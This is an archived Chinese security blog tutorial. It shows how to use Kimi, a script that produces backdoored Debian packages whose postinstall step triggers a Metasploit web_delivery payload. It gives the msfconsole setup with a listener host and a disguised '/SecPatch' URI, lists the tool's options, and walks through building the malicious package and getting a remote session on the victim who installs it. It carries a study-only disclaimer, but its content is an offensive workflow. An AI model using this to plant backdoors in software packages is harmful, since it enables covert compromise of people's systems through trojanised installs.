---
title: Linux_inject_kimi | MSF | kali linux 2017
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/Linux-inject-kimi.html
published_at: '2017-10-15'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- Metasploit
summary: 视频演示： 简介12345678910Kimi的名字灵感来源于“Kimimaro”，是动画片“火影忍者”的动画片之一。Kimi是一个为metasploit生成恶意debian软件包的脚本它由bash文件组成。 bash文件被部署到“/usr/local
  /bin/”目录中。当受害者尝试安装deb包由于postinst文...
license: 版权归原作者所有
content_hash: sha256:c36ba64a335396c321d22a5df3bb03ca0df9dfc04e21336f720ff15d47b9a5b6
---

> **原文标题**：Linux_inject_kimi | MSF | kali linux 2017
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/Linux-inject-kimi.html>
> **发布日期**：2017-10-15 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

## 视频演示：

## 简介

```markdown
Kimi的名字灵感来源于“Kimimaro”，是动画片“火影忍者”的动画片之一。
Kimi是一个为metasploit生成恶意debian软件包的脚本
它由bash文件组成。 bash文件被部署到“/usr/local /bin/”目录中。
当受害者尝试安装deb包由于postinst文件时，后门被执行
Bash文件注入，也像一些受害者执行时的系统命令
攻击者与会话点击。
- 完全独立 意味着用户不需要安装任何debian包创建者
- 可以与任何有效载荷发生器集成，
Kimi基本上取决于web_delivery模块，每件事情都是自动化的。
所有的攻击者需要做以下设置：
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508039936984.jpg)

```
msf > use exploit/multi/script/web_delivery
msf exploit(web_delivery) > set srvhost 192.168.0.102
srvhost => 192.168.0.102
msf exploit(web_delivery) > set uripath /SecPatch
uripath => /SecPatch
msf exploit(web_delivery) > set Lhost 192.168.0.102
Lhost => 192.168.0.102
msf exploit(web_delivery) > show options
msf exploit(web_delivery) > exploit
```

github: <https://github.com/ChaitanyaHaritash/kimi>

**声明：本文内容仅供交流学习使用，一切由使用者造成的法律问题，均由使用者自行承担！本站及作者概不负责！**
制作这种过程也是很简单,先来简单的看下帮助参数

```
  -h, --help         列举一些帮助参数
  -n NAME,  -n  参数 后面需要跟上Deb包的名称
  -l LHOST, --lhost （-l 参数 后面需要跟上本机的IP	地址）
                        LHOST, for Handler
  -V VERS,  （-V 参数跟上随意指定版本信息以区分之前的包）
  -a ARCH, --arch ARCH  Architecture (i386/amd64) （-a 参数 需指定平台架构 如i386/amd64）
```

## 使用

那么我们来简单看下需要用的参数:
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041138026.jpg)

&nbsp;

1.首先需要一个Deb 包：我这里随便弄了个包 之前有在 <http://www.ggsec.cn/Debinject.html> 用到过。
我这里重命名为f。便于写。

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041076595.jpg)

那么-n 的参数跟上 f （以包名称为准）

2.填上ip地址 -l 192.168.1.103
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041273641.jpg)

&nbsp;

3.添加平台架构 -a amd64 (我这里是64位的 所以填写amd64，根据目标机情况填写 )

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041369868.jpg)

4.添加版本-V 参数跟上随意指定版本信息以区分之前的包

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041517597.jpg)

## 生成并解压，得到会话

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508041977046.jpg)

&nbsp;
生成了backdoor

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042235136.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042297286.jpg)

&nbsp;

在此期间会开启虚拟终端（xterm）
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042427222.jpg)

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042205105.jpg)

&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042169268.jpg)

&nbsp;
这个是xterm

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042349332.jpg)

解压backdoor

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508042528761.jpg)

并且得到会话
&nbsp;

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/1508037428945.jpg)
